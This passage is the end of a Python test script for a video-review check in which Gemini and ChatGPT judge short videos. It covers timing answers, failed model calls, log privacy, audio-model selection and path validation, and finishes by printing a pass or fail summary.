      and not vc.judge({}, _real)["ok"])
check("video check: the question asks for total seconds, and 3.24 for 3 min 24 s still fails",
      "total number of seconds" in vc.ASK.format(what="video", verb="hear", extra="", seen="") and not vc.judge({**_good, "last_sound_at": 3.24}, {**_real, "last_sound": 204.0})["ok"])
check("video check: one failed call is never a pass",
      not vc.report("x", _real, {"Gemini": ("m", _good, vc.judge(_good, _real)), "ChatGPT": ("down", None, None)})[1]
      and vc.report("x", _real, {"Gemini": ("m", _good, vc.judge(_good, _real))})[1] and not vc.report("x", _real, {})[1])
check("video check: only files under visuals/ can be read",
      vc.PATH.fullmatch("visuals/tech-shorts/2026-12-19-a/short.mp4") and not any(vc.PATH.fullmatch(b) for b in
      ("slack-chat.jsonl", "visuals/../slack-chat.jsonl", "visuals/a/b.md", "visuals/a/b.mp4?ref=x", "/visuals/a/b.mp4", "visuals/a/../b.mp4")))
_pub = vc.public({"Gemini": ("m", {**_good, "speech": "SECRET", "feels": "SECRET"}, vc.judge(_good, _real)), "ChatGPT": ("SECRET", None, None)}, False)
check("video check: the public log shows verdicts, never what is in the video", "SECRET" not in _pub and _pub.strip().endswith("VIDEO CHECK: FIX"))
check("video check: the newest plain audio model is picked",
      vc.audio_model(["gpt-5.5", "gpt-audio", "gpt-audio-1.5", "gpt-audio-mini", "gpt-audio-2025-08-28"]) == "gpt-audio-1.5" and vc.audio_model(["gpt-5.5"]) is None)
_say = "we broke five apps in our test cluster and gave it a read only account so it can not change anything at all today"
def _words(g, c):
    got = {"Gemini": ("m", g, vc.judge(g, _real)), "ChatGPT": ("m", c, vc.judge(c, _real))}
    vc.by_words(got); return vc.report("x", _real, got)[1]
_g, _c = {**_good, "speech": _say}, {**_good, "speech": _say, "last_sound_at": 35}
check("video check: ChatGPT with a wrong clock passes only by hearing the words Gemini heard",
      _words(_g, _c) and not _words(_g, {**_c, "speech": "none"}) and not _words(_g, {**_c, "speech": "a person talks about something " * 5})
      and not _words({**_g, "speech": "hello there"}, {**_c, "speech": "hello there"}))
check("video check: by its words, a must-fix or a mute still blocks, and Gemini's clock must be right",
      not _words(_g, {**_c, "would_mute": True}) and not _words(_g, {**_c, "problems": [{"must_fix": True}]})
      and not _words({**_g, "last_sound_at": 35}, _c) and not _words({**_g, "last_sound_at": 35}, _g))
got = {"Gemini": ("m", _g, vc.judge(_g, _real)), "ChatGPT": ("down", None, None)}; vc.by_words(got)
check("video check: by its words, a failed call stays a failed call", not vc.report("x", _real, got)[1])

print("\nALL PASSED" if not fails else f"\n{fails} FAILED"); sys.exit(1 if fails else 0)
